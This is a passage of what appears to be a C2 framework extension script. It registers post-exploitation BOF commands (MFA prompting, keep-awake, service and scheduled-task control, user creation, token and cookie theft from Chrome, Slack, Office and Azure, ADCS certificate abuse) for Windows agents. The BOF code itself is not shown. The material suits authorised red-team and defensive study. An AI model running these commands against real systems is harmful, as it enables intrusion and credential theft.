    let bof_params = ax.bof_pack("int", [number]);
    let bof_path = ax.script_dir() + "ask_mfa/ask_mfa." + ax.arch(id) + ".o";
    ax.execute_alias(id, cmdline, `execute bof ${bof_path} ${bof_params}`, "Task: Ask MFA");
});

var cmd_stayawake = ax.create_command("stayawake", "Keep the system and/or display awake (SetThreadExecutionState)", "stayawake 1 0 1");
cmd_stayawake.addArgInt("awake", true, "Keep the system awake: 0 or 1");
cmd_stayawake.addArgInt("away", "Away mode: 0 or 1 (only with awake 1)", 0);
cmd_stayawake.addArgInt("display", "Keep the display awake: 0 or 1 (only with awake 1)", 0);
cmd_stayawake.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let awake = parsed_json["awake"], away = parsed_json["away"] || 0, display = parsed_json["display"] || 0;
    for (let v of [awake, away, display]) {
        if (v !== 0 && v !== 1) throw new Error("awake, away and display must each be 0 or 1");
    }
    if (awake === 0 && (away !== 0 || display !== 0)) {
        throw new Error("away and display cannot be set when awake is 0");
    }
    let bof_params = ax.bof_pack("short,short,short", [awake, away, display]);
    let bof_path = ax.script_dir() + "stayawake/stayawake." + ax.arch(id) + ".o";
    ax.execute_alias(id, cmdline, `execute bof ${bof_path} ${bof_params}`, "Task: Stay awake");
});

var group_remote = ax.create_commands_group("Remote-BOF", [
    cmd_sc_description,
    cmd_sc_config,
    cmd_sc_failure,
    cmd_sc_create,
    cmd_sc_delete,
    cmd_sc_stop,
    cmd_sc_start,
    cmd_reg_set,
    cmd_reg_delete,
    cmd_reg_save,
    cmd_schtaskscreate,
    cmd_schtasksdelete,
    cmd_schtasksstop,
    cmd_schtasksrun,
    cmd_procdump,
    cmd_processlisthandles,
    cmd_processdestroy,
    cmd_suspend,
    cmd_resume,
    cmd_enableuser,
    cmd_setuserpass,
    cmd_addusertogroup,
    cmd_adduser,
    cmd_unexpireuser,
    cmd_chromekey,
    cmd_slackkey,
    cmd_office_tokens,
    cmd_slack_cookie,
    cmd_global_unprotect,
    cmd_adcs_request,
    cmd_make_token_cert,
    cmd_get_azure_token,
    cmd_get_priv,
    cmd_shutdown,
    cmd_shspawnas,
    cmd_disableuser,
    cmd_ask_mfa,
    cmd_stayawake
]);
ax.register_commands_group(group_remote, ["beacon", "gopher", "kharon"], ["windows"], []);
